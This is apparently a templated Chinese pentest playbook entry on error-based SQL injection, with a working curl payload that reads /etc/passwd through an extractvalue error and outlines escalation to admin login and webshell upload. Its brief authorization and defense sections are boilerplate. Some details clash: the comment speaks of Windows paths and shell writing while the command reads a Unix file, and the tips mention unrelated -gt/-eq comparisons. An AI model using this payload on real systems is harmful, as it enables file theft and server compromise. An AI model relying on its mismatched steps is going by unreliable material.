---
title: "SQL 注入：报错注入"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,报错注入,next-gen,appsec,sqli-error-impact,md,报错注入｜web应用安全·影响与组合阶段｜sql,——,危害升级与链式组合"
entry: "- 升级链每一步均有证据，最终危害可量化"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-error-impact.md"
---

# SQL 注入：报错注入

> 域：Web应用安全 · 阶段：影响与组合 · 难度：入门
> 定位：SQL 注入：报错注入 —— 危害升级与链式组合

## 目标与场景
利用数据库报错回显提取数据：适用于错误信息可见的接口，是注入判定的最快路径。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 影响升级：file_priv 读文件 / 写 webshell（Windows 路径）
curl -s "http://target/item?id=1 AND extractvalue(1,concat(0x7e,(SELECT LOAD_FILE('/etc/passwd')),0x7e))"
# 联合查询到后台账号 → 登录管理台 → 传 shell（见 upload-bypass）
```

## 验证方法
- 升级链每一步均有证据，最终危害可量化

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-error
- 用 skill_search 检索：组合拳
- 用 skill_search 检索：横向
